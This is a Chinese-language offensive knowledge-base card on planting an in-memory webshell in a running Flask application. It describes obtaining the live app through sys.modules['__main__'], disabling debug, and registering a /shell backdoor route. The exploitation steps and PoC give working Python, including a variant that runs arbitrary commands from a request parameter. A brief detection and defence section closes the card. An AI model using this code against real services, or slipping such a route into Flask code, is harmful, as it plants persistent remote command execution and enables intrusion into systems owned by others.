---
id: web-python-framework-flask-main-module-app-add-url-route-echo
title: Flask 非 debug 回显：sys.modules[__main__] 取运行中 app、debug=False 后 add_url_rule 注册 /shell 后门路由
type: scenario
domain: web
path: web/python/framework
technique: flask-main-module-app-add-route-runtime-echo
tags:
- python
- flask
- memshell
- add-url-rule
- sys-modules
- no-egress
- command-echo
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:32:11+08:00'
  notes: 已对照原文与图02-04核对：import app 得到新实例（id 不同）、sys.modules['__main__'].__dict__['app'] 取运行中 app、debug 模式下首请求后 add_url_rule 抛 setup AssertionError、app.debug=False 后添加 /shell 成功回显 dir。修正『uvicorn/werkzeug』表述。未验证点：Flask 版本未给出，debug=False 绕过为旧版行为，卡内已提示高版本需重置 _got_first_request。
url: /docs/web/python/framework/web-python-framework-flask-main-module-app-add-url-route-echo/
draft: false
kb_aliases:
- Flask 不出网内存马回显
- sys.modules __main__ 取 app
- import app 不是同一个 app
- debug=False 后 add_url_rule
- Flask 运行期加路由
- /shell 后门路由
- Flask 内存马
---

## 一句话结论

Flask 非 debug 模式下没有调试页可回显，可在拿到 eval/exec 后从 `sys.modules['__main__'].__dict__['app']` 取到**正在运行**的 Flask 实例（直接 `import app` 会得到另一个全新实例，路由加了也不生效），再调用 `app.add_url_rule('/shell','shell',lambda: os.popen('dir').read())` 在内存里注册后门路由，访问 `/shell` 即可拿到命令输出；原文观察 debug 模式下首个请求后调用 `add_url_rule` 会抛 setup 相关 AssertionError，先把 `app.debug=False` 再添加即可成功。

## 原理

- **模块缓存**：`sys.modules` 是 Python 启动后维护的已导入模块字典，`__main__` 对应正在执行的入口模块（这里是 `app.py`）。`eval`/`exec` 在 `app.py` 的模块上下文执行，因此 `sys.modules['__main__'].__dict__['app']` 就是 Werkzeug/WSGI 服务器正在跑的那个 Flask 对象。
- **为什么 `import app` 不行**：`import app` 会以模块名 `app` 重新加载/执行 `app.py`，产生一个新的 `app = Flask(__name__)` 实例；它的 `id()` 与运行中实例不同（原文图 02：3125760810960 vs 3125785656000），向新实例 `add_url_rule` 只修改了内存中的另一个对象，HTTP 请求不会经过它，访问新路由 404。
- **运行期注册路由**：Flask 的路由表是 `app.url_map`，`add_url_rule(rule, endpoint, view_func)` 把 `Rule` 加入 `url_map` 并把 `view_func` 放进 `app.view_functions`；这些结构在进程内一直有效，新增路由无需重启，属于内存马。视图函数直接 `os.popen('dir').read()` 返回命令输出，形成回显 webshell。
- **原文的 setup 报错**：在 debug 模式下，原文在首个请求处理后再调用 `add_url_rule` 触发 `AssertionError: A setup function was called after the first request was handled...`（图 03）。原文的处理是先执行 `app.debug=False` 再添加路由，随后 `/shell` 返回 `dir` 输出（图 04）；该行为与 Flask 版本相关，不同版本可能需要重置 `_got_first_request` 等其它绕过（见既有卡 `web-python-framework-flask-route-registration-memshell`）。
- **适用边界**：只在当前工作进程内生效，多 worker 需对每个进程分别注入；应用重启即消失；需要攻击者能请求新路径。

## 触发条件

- 已在 Flask 应用进程内拿到任意 Python 代码执行（pickle 反序列化、SSTI、eval 注入等）。
- 代码执行上下文能访问 `sys.modules['__main__']`，且 app 实例以模块全局变量形式存在（`app = Flask(__name__)` 的常见写法）。
- 目标不出网或无调试页，需要另开回显通道；攻击者能访问目标端口。
- `add_url_rule` 在该 Flask 版本/模式下允许运行期调用（原文环境经 `debug=False` 后成功）。

## 利用步骤

1. 通过 eval/exec 执行：
   ```python
   import sys, os
   app = sys.modules['__main__'].__dict__['app']
   app.debug = False
   app.add_url_rule('/shell', 'shell', lambda: os.popen('dir').read())
   ```
2. 访问 `http://target:5000/shell`，页面返回 `dir` 输出（原文图 04）。
3. 将 lambda 换成读取请求参数执行命令（如 `lambda: os.popen(__import__('flask').request.args.get('c')).read()`）即得交互式命令回显。
4. 若 debug=False 仍抛错，按目标 Flask 版本改用 `app._got_first_request = False` 或直接操作 `app.url_map`/`app.view_functions`（见关联卡）。

## PoC

```python
import sys, os
sys.modules['__main__'].__dict__['app'].debug = False
sys.modules['__main__'].__dict__['app'].add_url_rule(
    '/shell', 'shell', lambda: os.popen('dir').read())
```

访问 `http://127.0.0.1:5000/shell` 返回目录列表。

对比（错误方式）：

```python
import app   # 新加载一个 app.py，得到全新 Flask 实例
app.app.add_url_rule('/shell','shell',lambda: __import__('os').popen('dir').read())
# 运行中的 app 未变化，/shell 404
```

## 变体与关联

- 既有卡 `web-python-framework-flask-route-registration-memshell`：Flask 3.x 下 `_got_first_request` 重置、`url_map.add`、覆盖 `view_functions` 等运行期注册内存马；本卡的差异是用 `sys.modules['__main__']` 从 eval 上下文找回运行中 app，并记录 debug=False 的绕过现象。
- 既有卡 `web-python-framework-fastapi-sys-modules-route-memshell`：FastAPI 版 sys.modules 遍历找 app。
- 既有卡 `web-python-deserialization-flask-pickle-after-request-command-echo`：同为 pickle eval 后不回显场景，改用 `after_request` 钩子回显，属于另一条内存马回显链。
- 变体：`app.view_functions['index'] = ...` 覆盖已有视图；多 worker 需逐进程注入；重启失效。

## 检测与防御

- 运行中的 Flask 路由表/`view_functions` 与启动时快照做对比检测（内存马检测思路见 `defense-detection-flask-memshell-pyrasite-inspect`）。
- 禁止对不可信数据做 pickle/ eval；生产关闭 debug；限制请求参数中出现 `add_url_rule`/`url_map`/`__main__` 等特征。
- 应用重启/滚动更新清除内存马；对异常新增路由与命令输出响应做告警。

## 参考验证要点

- 原文图 02：`sys.modules['__main__'].__dict__['app']` 与 `import app` 得到的 app 的 `id()` 不同（3125760810960 vs 3125785656000）。
- 原文图 03：debug 模式下首个请求后 `add_url_rule` 抛出 `AssertionError: A setup function was called after the first request was handled...`。
- 原文图 04：设置 `debug=False` 后添加 `/shell`，访问返回 `dir` 输出。
- 原文为 CTF 场景，未给 Flask 版本；`debug=False` 绕过行为与版本相关，卡 confidence 标 medium，投产前需按目标版本验证。
